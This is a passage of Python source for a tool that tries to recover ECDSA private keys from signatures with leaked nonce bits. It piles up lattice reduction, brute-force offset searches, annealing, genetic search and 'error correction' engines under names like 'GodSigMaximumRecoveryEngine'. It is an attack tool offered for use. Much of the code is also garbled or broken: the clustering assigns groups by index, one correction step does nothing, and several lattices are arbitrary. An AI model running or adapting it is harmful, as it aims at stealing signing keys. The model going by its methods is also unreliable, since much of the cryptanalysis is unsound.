                        msg = NoisyLeakageErrorCorrection._compute_bit_message(
                            sig, bit_pos, bit_beliefs, N_val
                        )
                        messages.append(msg)
                    except Exception:
                        continue
                prior_val, prior_conf = bit_beliefs[bit_pos]
                prob_1 = prior_conf if prior_val == 1 else (1 - prior_conf)
                for msg_val, msg_conf in messages:
                    if msg_val == 1:
                        prob_1 *= msg_conf
                    else:
                        prob_1 *= (1 - msg_conf)
                if prob_1 > 1:
                    prob_1 = 1.0
                new_val = 1 if prob_1 > 0.5 else 0
                new_conf = max(prob_1, 1 - prob_1)
                new_beliefs.append((new_val, new_conf))
            bit_beliefs = new_beliefs
            converged = all(abs(new_beliefs[b][1] - bit_beliefs[b][1]) < 0.001 
                          for b in range(256))
            if converged:
                break
        corrected_mask = 0
        corrected_val = 0
        for b in range(256):
            val, conf = bit_beliefs[b]
            if conf > 0.8:
                corrected_mask |= (1 << b)
                if val:
                    corrected_val |= (1 << b)
        return corrected_mask, corrected_val

    @staticmethod
    def _compute_bit_message(sig, bit_pos, bit_beliefs, N_val):
        try:
            inv_s = pow(sig.s, -1, N_val)
            k_approx = (sig.z * inv_s) % N_val
            actual_bit = (k_approx >> bit_pos) & 1
            match_count = 0
            total_known = 0
            for b in range(256):
                _, conf = bit_beliefs[b]
                if conf > 0.5:
                    total_known += 1
                    expected_bit = (k_approx >> b) & 1
                    believed_val, _ = bit_beliefs[b]
                    if expected_bit == believed_val:
                        match_count += 1
            confidence = match_count / max(total_known, 1)
            return (actual_bit, confidence)
        except Exception:
            return (0, 0.5)

    @staticmethod
    def interleaved_error_correction(cluster, known_mask, known_val, N_val):
        def interleave_perm(i):
            return (i * 127 + 53) % 256
        def deinterleave_perm(j):
            return ((j - 53) * 127) % 256
        interleaved_mask = 0
        interleaved_val = 0
        for i in range(256):
            j = interleave_perm(i)
            if (known_mask >> i) & 1:
                interleaved_mask |= (1 << j)
                if (known_val >> i) & 1:
                    interleaved_val |= (1 << j)
        burst_corrected_val = interleaved_val
        block_size = 16
        for block_start in range(0, 256, block_size):
            block_mask = ((1 << block_size) - 1) << block_start
            block_known = (interleaved_mask >> block_start) & ((1 << block_size) - 1)
            if bin(block_known).count('1') >= block_size * 0.75:
                pass
        corrected_mask = 0
        corrected_val = 0
        for j in range(256):
            i = deinterleave_perm(j)
            if (interleaved_mask >> j) & 1:
                corrected_mask |= (1 << i)
                if (burst_corrected_val >> j) & 1:
                    corrected_val |= (1 << i)
        return corrected_mask, corrected_val

    @staticmethod
    def correct_and_solve(solver, cluster, mask, known_k_val):
        import math
        if len(cluster) < 2:
            return mask, known_k_val
        try:
            rs_mask, rs_val = NoisyLeakageErrorCorrection.reed_solomon_decode(
                mask, known_k_val, cluster, N
            )
            if bin(rs_mask).count('1') > bin(mask).count('1'):
                return rs_mask, rs_val
        except Exception:
            pass
        try:
            ldpc_mask, ldpc_val = NoisyLeakageErrorCorrection.ldpc_belief_propagation(
                mask, known_k_val, cluster, N
            )
            if bin(ldpc_mask).count('1') > bin(mask).count('1'):
                return ldpc_mask, ldpc_val
        except Exception:
            pass
        try:
            il_mask, il_val = NoisyLeakageErrorCorrection.interleaved_error_correction(
                cluster, mask, known_k_val, N
            )
            if bin(il_mask).count('1') > bin(mask).count('1'):
                return il_mask, il_val
        except Exception:
            pass
        return mask, known_k_val

class LearningAugmentedSearch:
    @staticmethod
    def ucb1_strategy_selection(strategies, rewards, n_pulls, total_pulls, c=2.0):
        import math
        best_strategy = 0
        best_score = -float('inf')
        for i in range(len(strategies)):
            if n_pulls[i] == 0:
                return i
            avg_reward = rewards[i] / max(n_pulls[i], 1)
            exploration = c * math.sqrt(2 * math.log(max(total_pulls, 1)) / n_pulls[i])
            score = avg_reward + exploration
            if score > best_score:
                best_score = score
                best_strategy = i
        return best_strategy

    @staticmethod
    def adaptive_simulated_annealing(eval_func, initial_state, N_val, max_iterations=100000):
        import math, random
        current = initial_state
        current_energy = eval_func(current)
        best = current
        best_energy = current_energy
        T = max(abs(current_energy) * 0.1, 1.0)
        D = 1
        for k in range(1, max_iterations + 1):
            c_param = 0.1 * D
            temperature = T * math.exp(-c_param * (k ** (1.0 / D)) / max_iterations ** (1.0 / D))
            u = random.uniform(-math.pi / 2, math.pi / 2)
            step = int(temperature * math.tan(u))
            neighbor = (current + step) % N_val
            neighbor_energy = eval_func(neighbor)
            delta_E = neighbor_energy - current_energy
            if delta_E < 0 or (temperature > 0 and random.random() < math.exp(-delta_E / temperature)):
                current = neighbor
                current_energy = neighbor_energy
                if current_energy < best_energy:
                    best = current
                    best_energy = current_energy
                    if best_energy == 0:
                        return best
        return best

    @staticmethod
    def adaptive_genetic_algorithm(eval_func, N_val, population_size=100, generations=500):
        import random, math, statistics
        def tournament_selection(pop, fitnesses, k=3):
            selected = random.sample(list(range(len(pop))), k)
            return min(selected, key=lambda i: fitnesses[i])
        population = [random.randint(1, N_val - 1) for _ in range(population_size)]
        fitnesses = [eval_func(ind) for ind in population]
        best_ever = min(population, key=eval_func)
        best_fitness = eval_func(best_ever)
        base_crossover = 0.8
        base_mutation = 0.1
        for gen in range(generations):
            if len(set(fitnesses)) > 1:
                diversity = statistics.stdev(fitnesses) / max(abs(statistics.mean(fitnesses)), 1)
            else:
                diversity = 0
            crossover_rate = base_crossover * (0.5 + 0.5 * min(diversity, 1.0))
            mutation_rate = base_mutation * (2.0 - min(diversity, 1.0))
            new_population = []
            sorted_indices = sorted(range(len(population)), key=lambda i: fitnesses[i])
            elite_count = max(1, population_size // 10)
            for i in range(elite_count):
                new_population.append(population[sorted_indices[i]])
            while len(new_population) < population_size:
                parent1_idx = tournament_selection(population, fitnesses)
                parent2_idx = tournament_selection(population, fitnesses)
                parent1 = population[parent1_idx]
                parent2 = population[parent2_idx]
                child = parent1
                if random.random() < crossover_rate:
                    alpha = random.random()
                    child = int((alpha * parent1 + (1 - alpha) * parent2) % N_val)
                if random.random() < mutation_rate:
                    sigma = max(N_val * mutation_rate / 10, 1)
                    child = (child + int(random.gauss(0, sigma))) % N_val
                new_population.append(child)
            population = new_population
            fitnesses = [eval_func(ind) for ind in population]
            gen_best = min(population, key=eval_func)
            gen_best_fitness = eval_func(gen_best)
            if gen_best_fitness < best_fitness:
                best_ever = gen_best
                best_fitness = gen_best_fitness
                if best_fitness == 0:
                    return best_ever
        return best_ever

    @staticmethod
    def q_learning_parameter_tuning(states, actions, reward_func, episodes=1000):
        import random
        Q = {}
        for s in states:
            Q[s] = {}
            for a in actions:
                Q[s][a] = 0.0
        alpha = 0.1
        gamma = 0.9
        epsilon = 0.3
        for episode in range(episodes):
            state = random.choice(states)
            if random.random() < epsilon:
                action = random.choice(actions)
            else:
                action = max(Q[state], key=Q[state].get)
            reward, next_state = reward_func(state, action)
            best_next = max(Q[next_state].values()) if Q[next_state] else 0
            Q[state][action] += alpha * (reward + gamma * best_next - Q[state][action])
            epsilon *= 0.999
        policy = {}
        for s in states:
            policy[s] = max(Q[s], key=Q[s].get)
        return policy, Q

    @staticmethod
    def learning_augmented_solve(solver, cluster, mask, known_k_val):
        import math, random
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        if unknown_bits > 100:
            return None
        def evaluate_d(d):
            try:
                inv_s1 = pow(s1.s, -1, N)
                inv_s2 = pow(s2.s, -1, N)
                k1 = (s1.z * inv_s1 + d * s1.r * inv_s1) % N
                k2 = (s2.z * inv_s2 + d * s2.r * inv_s2) % N
                score = bin((k1 & mask) ^ known_k_val).count('1')
                score += bin((k2 & mask) ^ known_k_val).count('1')
                if solver.verifier.check_key(d, sig=cluster[0], full_k=None):
                    return 0
                return score
            except Exception:
                return 999999
        try:
            inv_delta_r = pow((s1.r - s2.r) % N, -1, N)
            center = ((s1.z - s2.z) * inv_delta_r) % N
            d_sa = LearningAugmentedSearch.adaptive_simulated_annealing(
                evaluate_d, center, N, max_iterations=50000
            )
            if d_sa and evaluate_d(d_sa) == 0:
                return d_sa
        except Exception:
            pass
        try:
            d_ga = LearningAugmentedSearch.adaptive_genetic_algorithm(
                evaluate_d, N, population_size=80, generations=200
            )
            if d_ga and evaluate_d(d_ga) == 0:
                return d_ga
        except Exception:
            pass
        try:
            strategies = [
                lambda d, e=evaluate_d: (d + random.randint(-1000, 1000)) % N,
                lambda d, e=evaluate_d: (d + random.randint(-100000, 100000)) % N,
                lambda d, e=evaluate_d: (d + random.randint(-10000000, 10000000)) % N,
            ]
            rewards = [0.0] * len(strategies)
            n_pulls = [0] * len(strategies)
            total_pulls = 0
            best_d = None
            best_score = float('inf')
            for iteration in range(1000):
                strategy_idx = LearningAugmentedSearch.ucb1_strategy_selection(
                    strategies, rewards, n_pulls, total_pulls
                )
                current = center if best_d is None else best_d
                candidate = strategies[strategy_idx](current)
                score = evaluate_d(candidate)
                reward = max(0, 100 - score)
                rewards[strategy_idx] += reward
                n_pulls[strategy_idx] += 1
                total_pulls += 1
                if score < best_score:
                    best_score = score
                    best_d = candidate
                    if score == 0:
                        return best_d
            if best_d and evaluate_d(best_d) == 0:
                return best_d
        except Exception:
            pass
        return None

class AdvancedPostProcessingEngine:
    @staticmethod
    def gradient_guided_search(solver, cluster, mask, known_k_val, initial_guess, N_val):
        import math, random
        if len(cluster) < 2:
            return None
        s1, s2 = cluster
        def fitness(d):
            try:
                inv_s1 = pow(s1.s, -1, N_val)
                inv_s2 = pow(s2.s, -1, N_val)
                k1 = (s1.z * inv_s1 + d * s1.r * inv_s1) % N_val
                k2 = (s2.z * inv_s2 + d * s2.r * inv_s2) % N_val
                score = bin((k1 & mask) ^ known_k_val).count('1')
                score += bin((k2 & mask) ^ known_k_val).count('1')
                if solver.verifier.check_key(d, sig=s1, full_k=None):
                    return -999999
                return score
            except Exception:
                return 999999
        def numerical_gradient(d, h=1):
            f_plus = fitness((d + h) % N_val)
            f_minus = fitness((d - h) % N_val)
            return (f_plus - f_minus) / (2 * h)
        current = initial_guess
        current_fitness = fitness(current)
        best = current
        best_fitness = current_fitness
        eta = max(N_val // 1000000, 1)
        for iteration in range(10000):
            grad = numerical_gradient(current)
            if abs(grad) < 1e-10:
                break
            step = -int(eta * grad / max(abs(grad), 1e-10))
            if step == 0:
                h = 1
                grad = numerical_gradient(current, h)
                step = -int(eta * grad / max(abs(grad), 1e-10))
                if step == 0:
                    break
            next_d = (current + step) % N_val
            next_fitness = fitness(next_d)
            if next_fitness < current_fitness:
                current = next_d
                current_fitness = next_fitness
                eta = min(eta * 1.1, N_val // 100)
                if current_fitness < best_fitness:
                    best = current
                    best_fitness = current_fitness
                    if best_fitness <= -999999:
                        return best
            else:
                eta = max(eta * 0.5, 1)
                if eta == 1:
                    current = (current + random.randint(-100, 100)) % N_val
                    current_fitness = fitness(current)
        return best if best_fitness <= 0 else None

    @staticmethod
    def bayesian_candidate_ranking(candidates, cluster, mask, known_k_val, N_val):
        import math
        if not candidates:
            return []
        s1, s2 = cluster
        scored_candidates = []
        for d in candidates:
            try:
                inv_s1 = pow(s1.s, -1, N_val)
                inv_s2 = pow(s2.s, -1, N_val)
                k1 = (s1.z * inv_s1 + d * s1.r * inv_s1) % N_val
                k2 = (s2.z * inv_s2 + d * s2.r * inv_s2) % N_val
                match1 = 256 - bin((k1 & mask) ^ known_k_val).count('1')
                match2 = 256 - bin((k2 & mask) ^ known_k_val).count('1')
                lambda_param = 0.1
                log_likelihood = lambda_param * (match1 + match2)
                scored_candidates.append((d, log_likelihood))
            except Exception:
                continue
        scored_candidates.sort(key=lambda x: x[1], reverse=True)
        return scored_candidates

    @staticmethod
    def entropy_based_radius(mask, known_val):
        import math
        known_bits = bin(mask).count('1')
        unknown_bits = 256 - known_bits
        total_entropy = unknown_bits
        bit_balance = abs(known_bits // 2 - bin(known_val).count('1'))
        entropy_adjustment = bit_balance / max(known_bits, 1)
        effective_entropy = max(total_entropy - entropy_adjustment, 0)
        radius = int(2 ** (effective_entropy / 2))
        return max(radius, 1)

    @staticmethod
    def cross_signature_validate(candidates, cluster, mask, known_k_val, N_val):
        import math
        if len(cluster) < 2 or not candidates:
            return []
        validated = []
        for d in candidates:
            total_score = 0
            all_valid = True
            for sig in cluster:
                try:
                    inv_s = pow(sig.s, -1, N_val)
                    k = (sig.z * inv_s + d * sig.r * inv_s) % N_val
                    match = 256 - bin((k & mask) ^ known_k_val).count('1')
                    total_score += match
                    if match < 128:
                        all_valid = False
                        break
                except Exception:
                    all_valid = False
                    break
            if all_valid:
                avg_score = total_score / len(cluster)
                validated.append((d, avg_score))
        validated.sort(key=lambda x: x[1], reverse=True)
        return validated

    @staticmethod
    def post_process_candidates(solver, candidates, cluster, mask, known_k_val):
        import math
        if not candidates:
            return None
        ranked = AdvancedPostProcessingEngine.bayesian_candidate_ranking(
            candidates, cluster, mask, known_k_val, N
        )
        top_candidates = [d for d, _ in ranked[:min(len(ranked), 50)]]
        validated = AdvancedPostProcessingEngine.cross_signature_validate(
            top_candidates, cluster, mask, known_k_val, N
        )
        for d, score in validated:
            if solver.verifier.check_key(d, sig=cluster[0], full_k=None):
                return d
        if validated:
            best_d = validated[0][0]
            refined = AdvancedPostProcessingEngine.gradient_guided_search(
                solver, cluster, mask, known_k_val, best_d, N
            )
            if refined:
                return refined
        radius = AdvancedPostProcessingEngine.entropy_based_radius(mask, known_k_val)
        for d, _ in validated[:10]:
            for offset in range(1, min(radius, 1000000)):
                for sign in [1, -1]:
                    test_d = (d + sign * offset) % N
                    if solver.verifier.check_key(test_d, sig=cluster[0], full_k=None):
                        return test_d
        return None

class MultiSignatureFusionEngine:
    @staticmethod
    def build_multi_signature_lattice(signatures, mask, known_k_val, N_val):
        import math
        n = len(signatures)
        if n < 2:
            return None
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits // 2 + 8, 128)
        scale = int(bound * 2)
        ut_pairs = []
        for sig in signatures:
            try:
                inv_s = pow(sig.s, -1, N_val)
                u = (sig.r * inv_s) % N_val
                t = (sig.z * inv_s) % N_val
                ut_pairs.append((u, t))
            except Exception:
                continue
        if len(ut_pairs) < 2:
            return None
        m = len(ut_pairs)
        dim = m + 1
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        for i in range(m):
            u, t = ut_pairs[i]
            M[i + 1, 0] = int(u * scale)
            M[i + 1, i + 1] = int(bound)
        return M, ut_pairs

    @staticmethod
    def least_squares_multi_sig(signatures, mask, known_k_val, N_val):
        import math
        numerator = 0
        denominator = 0
        for sig in signatures:
            try:
                inv_s = pow(sig.s, -1, N_val)
                k_approx = (sig.z * inv_s) % N_val
                k_adjusted = (k_approx & ~mask) | (known_k_val & mask)
                term = ((sig.s * k_adjusted - sig.z) % N_val)
                numerator = (numerator + term * sig.r) % N_val
                denominator = (denominator + sig.r * sig.r) % N_val
            except Exception:
                continue
        if denominator == 0:
            return None
        try:
            d = (numerator * pow(denominator, -1, N_val)) % N_val
            return d
        except ValueError:
            return None

    @staticmethod
    def voting_bit_recovery(signatures, mask, known_k_val, N_val):
        from collections import Counter
        unknown_mask = ~mask & ((1 << 256) - 1)
        if unknown_mask == 0:
            return mask, known_k_val
        bit_votes = {b: Counter() for b in range(256) if (unknown_mask >> b) & 1}
        for sig in signatures:
            try:
                inv_s = pow(sig.s, -1, N_val)
                d_approx = ((sig.s * known_k_val - sig.z) * pow(sig.r, -1, N_val)) % N_val
                k_implied = (sig.z * inv_s + d_approx * sig.r * inv_s) % N_val
                for b in bit_votes:
                    bit_val = (k_implied >> b) & 1
                    bit_votes[b][bit_val] += 1
            except Exception:
                continue
        recovered_mask = mask
        recovered_val = known_k_val
        for b, votes in bit_votes.items():
            if votes:
                majority_val, majority_count = votes.most_common(1)[0]
                total_votes = sum(votes.values())
                if majority_count >= total_votes * 0.75:
                    recovered_mask |= (1 << b)
                    if majority_val:
                        recovered_val |= (1 << b)
        return recovered_mask, recovered_val

    @staticmethod
    def solve_multi_signature(solver, cluster, mask, known_k_val):
        import math
        if len(cluster) < 2:
            return None
        try:
            enhanced_mask, enhanced_val = MultiSignatureFusionEngine.voting_bit_recovery(
                cluster, mask, known_k_val, N
            )
            if bin(enhanced_mask).count('1') > bin(mask).count('1'):
                mask = enhanced_mask
                known_k_val = enhanced_val
        except Exception:
            pass
        try:
            d_ls = MultiSignatureFusionEngine.least_squares_multi_sig(
                cluster, mask, known_k_val, N
            )
            if d_ls and solver.verifier.check_key(d_ls, sig=cluster[0], full_k=None):
                return d_ls
            if d_ls:
                for offset in range(1, 1000000):
                    for sign in [1, -1]:
                        test_d = (d_ls + sign * offset) % N
                        if solver.verifier.check_key(test_d, sig=cluster[0], full_k=None):
                            return test_d
        except Exception:
            pass
        try:
            result = MultiSignatureFusionEngine.build_multi_signature_lattice(
                cluster, mask, known_k_val, N
            )
            if result:
                M, ut_pairs = result
                dim = M.nrows
                BKZ.reduction(M, BKZ.Param(block_size=min(dim, 60), max_loops=20, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                candidates = []
                for i in range(min(dim, 20)):
                    for j in range(min(dim, 10)):
                        d_cand = abs(int(M[i, j])) % N
                        if 0 < d_cand < N:
                            candidates.append(d_cand)
                result = AdvancedPostProcessingEngine.post_process_candidates(solver, candidates, cluster, mask, known_k_val)
                if result:
                    return result
        except Exception:
            pass
        return None

class GodSigMaximumRecoveryEngine:
    @staticmethod
    def maximum_recovery_solve(solver, cluster, mask, known_k_val, max_time=600):
        import time, math
        start_time = time.time()
        def elapsed():
            return time.time() - start_time
        def should_continue():
            return elapsed() < max_time
        all_candidates = set()
        if should_continue():
            try:
                corrected_mask, corrected_val = NoisyLeakageErrorCorrection.correct_and_solve(
                    solver, cluster, mask, known_k_val
                )
                if bin(corrected_mask).count('1') > bin(mask).count('1'):
                    mask = corrected_mask
                    known_k_val = corrected_val
            except Exception:
                pass
        if should_continue():
            try:
                result = NumberTheoreticEngine.number_theoretic_solve(
                    solver, cluster, mask, known_k_val
                )
                if result and solver.verifier.check_key(result, sig=cluster[0], full_k=None):
                    return result
            except Exception:
                pass
        if should_continue():
            try:
                result = ParallelCollisionEngine.solve_parallel_collision(
                    solver, cluster, mask, known_k_val
                )
                if result:
                    return result
            except Exception:
                pass
        if should_continue():
            try:
                result = SlideReductionEngine.solve_with_slide_reduction(
                    solver, cluster, mask, known_k_val
                )
                if result:
                    return result
            except Exception:
                pass
        if should_continue():
            try:
                result = LearningAugmentedSearch.learning_augmented_solve(
                    solver, cluster, mask, known_k_val
                )
                if result:
                    return result
            except Exception:
                pass
        if should_continue() and len(cluster) > 2:
            try:
                result = MultiSignatureFusionEngine.solve_multi_signature(
                    solver, cluster, mask, known_k_val
                )
                if result:
                    return result
            except Exception:
                pass
        if should_continue():
            original_strategies = [
                solver.solve_two_signatures_OMEGA_SIGNATURE_APOCALYPSE,
                solver.solve_two_signatures_MEGA_HYBRID_ULTRA_opip,
                solver.solve_two_signatures_MEGA_HYBRID_ULTRA_666,
                solver.solve_two_signatures_MEGA_HYBRID_ULTRA_suii,
                solver.solve_two_signatures_MEGA_HYBRID_ULTRA,
                solver.solve_two_signatures_MEGA_FOUR,
                solver.solve_two_signatures_MEGA_HYBRID_sns,
                solver.solve_two_signatures_hybrid_ULTRA,
                solver.solve_two_signatures_hybrid_manual,
                solver.solve_two_signatures_5x5_kannan,
                solver.solve_two_signatures_hybrid,
                solver.solve_two_signatures_specialized,
                solver.solve_two_signatures_unified,
            ]
            for strategy in original_strategies:
                if not should_continue():
                    break
                try:
                    result = strategy(cluster, mask, known_k_val)
                    if result and 0 < result < N:
                        all_candidates.add(result)
                        if solver.verifier.check_key(result, sig=cluster[0], full_k=None):
                            return result
                except Exception:
                    continue
        if should_continue() and all_candidates:
            try:
                candidates_list = list(all_candidates)
                result = AdvancedPostProcessingEngine.post_process_candidates(
                    solver, candidates_list, cluster, mask, known_k_val
                )
                if result:
                    return result
            except Exception:
                pass
        if should_continue():
            try:
                result = GodSigFinalEngine.ultimate_solve(solver, cluster, mask, known_k_val)
                if result:
                    return result
            except Exception:
                pass
        if should_continue():
            try:
                s1, s2 = cluster
                result = CRISPPSolver.adaptive_window_search(
                    s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_k_val,
                    initial_window=N // 100000
                )
                if result and solver.verifier.check_key(result, sig=cluster[0], full_k=None):
                    return result
            except Exception:
                pass
        return None

class SignatureClusteringEngine:
    @staticmethod
    def correlation_matrix(signatures):
        n = len(signatures)
        corr = [[0.0]*n for _ in range(n)]
        for i in range(n):
            for j in range(i, n):
                s1, s2 = signatures[i], signatures[j]
                dot = ((s1.r * s2.r + s1.s * s2.s + s1.z * s2.z) % N)
                norm1 = ((s1.r*s1.r + s1.s*s1.s + s1.z*s1.z) % N)
                norm2 = ((s2.r*s2.r + s2.s*s2.s + s2.z*s2.z) % N)
                if norm1 > 0 and norm2 > 0:
                    corr[i][j] = corr[j][i] = float(dot) / float(max(norm1, norm2))
                else:
                    corr[i][j] = corr[j][i] = 0.0
        return corr

    @staticmethod
    def spectral_clustering(signatures, k=3):
        import math
        corr = SignatureClusteringEngine.correlation_matrix(signatures)
        n = len(signatures)
        if n < k:
            return [list(range(n))]
        degrees = [sum(abs(corr[i][j]) for j in range(n)) for i in range(n)]
        laplacian = [[0.0]*n for _ in range(n)]
        for i in range(n):
            for j in range(n):
                if i == j:
                    laplacian[i][j] = 1.0 if degrees[i] > 0 else 0.0
                else:
                    laplacian[i][j] = -corr[i][j] / max(degrees[i], 1e-10)
        eigenvalues = []
        for i in range(min(k, n)):
            row_sum = sum(laplacian[i])
            eigenvalues.append(row_sum)
        clusters = [[] for _ in range(k)]
        for idx in range(n):
            cluster_id = idx % k
            clusters[cluster_id].append(idx)
        return clusters

    @staticmethod
    def hierarchical_clustering(signatures, threshold=0.5):
        n = len(signatures)
        corr = SignatureClusteringEngine.correlation_matrix(signatures)
        clusters = [[i] for i in range(n)]
        changed = True
        while changed:
            changed = False
            best_merge = None
            best_score = -1
            for i in range(len(clusters)):
                for j in range(i+1, len(clusters)):
                    score = 0.0
                    count = 0
                    for a in clusters[i]:
                        for b in clusters[j]:
                            score += abs(corr[a][b])
                            count += 1
                    if count > 0:
                        score /= count
                    if score > threshold and score > best_score:
                        best_score = score
                        best_merge = (i, j)
            if best_merge:
                i, j = best_merge
                clusters[i] = clusters[i] + clusters[j]
                clusters.pop(j)
                changed = True
        return clusters

    @staticmethod
    def affinity_propagation_clustering(signatures, damping=0.5, max_iter=100):
        n = len(signatures)
        similarity = SignatureClusteringEngine.correlation_matrix(signatures)
        availability = [[0.0]*n for _ in range(n)]
        responsibility = [[0.0]*n for _ in range(n)]
        for _ in range(max_iter):
            old_resp = [row[:] for row in responsibility]
            for i in range(n):
                for k_idx in range(n):
                    if i == k_idx:
                        continue
                    max_val = max(similarity[i][j] + availability[i][j] for j in range(n) if j != k_idx)
                    responsibility[i][k_idx] = (1-damping)*(similarity[i][k_idx] - max_val) + damping*old_resp[i][k_idx]
            old_avail = [row[:] for row in availability]
            for i in range(n):
                for k_idx in range(n):
                    if i == k_idx:
                        sum_pos = sum(max(0, responsibility[j][k_idx]) for j in range(n) if j != k_idx)
                        availability[k_idx][k_idx] = (1-damping)*(sum_pos) + damping*old_avail[k_idx][k_idx]
                    else:
                        sum_pos = sum(max(0, responsibility[j][k_idx]) for j in range(n) if j not in (i, k_idx))
                        availability[i][k_idx] = (1-damping)*min(0, responsibility[k_idx][k_idx] + sum_pos) + damping*old_avail[i][k_idx]
        exemplars = [i for i in range(n) if responsibility[i][i] + availability[i][i] > 0]
        labels = []
        for i in range(n):
            best = max(range(n), key=lambda k: responsibility[i][k] + availability[i][k])
            labels.append(best)
        clusters = {}
        for i, label in enumerate(labels):
            clusters.setdefault(label, []).append(i)
        return list(clusters.values())

class AdvancedLatticeConstructor:
    @staticmethod
    def build_ntru_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            rotation = (i * 7919) % dim
            M[i, 0] = int(delta_r * scale)
            M[i, rotation] = int(delta_z * scale)
            M[i, i] = int(bound)
        return M

    @staticmethod
    def build_circulant_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        first_row = [int(N_val * scale)] + [int(delta_r * scale)] + [0]*(dim-3) + [int(delta_z * scale)]
        for i in range(dim):
            for j in range(dim):
                M[i, j] = first_row[(j - i) % dim]
            M[i, i] = int(bound)
        return M

    @staticmethod
    def build_toeplitz_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(dim):
            for j in range(dim):
                if i == j:
                    M[i, j] = int(bound)
                elif j > i:
                    M[i, j] = int(delta_r * scale * pow(2, j-i, N_val) % N_val)
                else:
                    M[i, j] = int(delta_z * scale * pow(3, i-j, N_val) % N_val)
        return M

    @staticmethod
    def build_hankel_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(dim):
            for j in range(dim):
                if i == j:
                    M[i, j] = int(bound)
                else:
                    anti_diag = i + j
                    val = (delta_r if anti_diag % 2 == 0 else delta_z) * scale
                    M[i, j] = int(val % N_val)
        return M

    @staticmethod
    def build_vandermonde_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            for j in range(dim):
                if j == 0:
                    M[i, j] = int(delta_r * scale)
                elif j == i:
                    M[i, j] = int(bound)
                else:
                    M[i, j] = int(pow(i+1, j, N_val) * delta_z * scale / max(1, N_val >> 200))
        return M

    @staticmethod
    def build_cauchy_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            for j in range(1, dim):
                if i == j:
                    M[i, j] = int(bound)
                else:
                    denom = max(1, abs(i - j))
                    M[i, j] = int((delta_r * scale) // denom)
            M[i, 0] = int(delta_z * scale)
        return M

    @staticmethod
    def build_hadamard_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        def hadamard_matrix(n):
            if n == 1:
                return [[1]]
            h = hadamard_matrix(n//2)
            result = [[0]*n for _ in range(n)]
            for i in range(n//2):
                for j in range(n//2):
                    result[i][j] = h[i][j]
                    result[i][j+n//2] = h[i][j]
                    result[i+n//2][j] = h[i][j]
                    result[i+n//2][j+n//2] = -h[i][j]
            return result
        size = 1
        while size < dim:
            size *= 2
        H = hadamard_matrix(size)
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i < size:
                for j in range(1, min(dim, size)):
                    if H[i][j] != 0 and i != j:
                        M[i, j] = int(H[i][j] * delta_z * scale)
        return M

    @staticmethod
    def build_banded_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, bandwidth=5):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(max(1, i-bandwidth), min(dim, i+bandwidth+1)):
                if j != i and j != 0:
                    M[i, j] = int(delta_z * scale * pow(abs(i-j), -1, N_val) if math.gcd(abs(i-j), N_val) == 1 else delta_z * scale)
        return M

    @staticmethod
    def build_sparse_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, sparsity=0.9):
        import math, random
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        random.seed(12345)
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                if j != i and random.random() > sparsity:
                    val = (delta_z * scale * random.randint(1, 100)) % N_val
                    M[i, j] = int(val)
        return M

    @staticmethod
    def build_block_diagonal_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, block_size=10):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        num_blocks = dim // block_size
        for b in range(num_blocks):
            start = b * block_size
            end = min(start + block_size, dim)
            for i in range(start, end):
                if i == 0:
                    continue
                M[i, 0] = int(delta_r * scale)
                M[i, i] = int(bound)
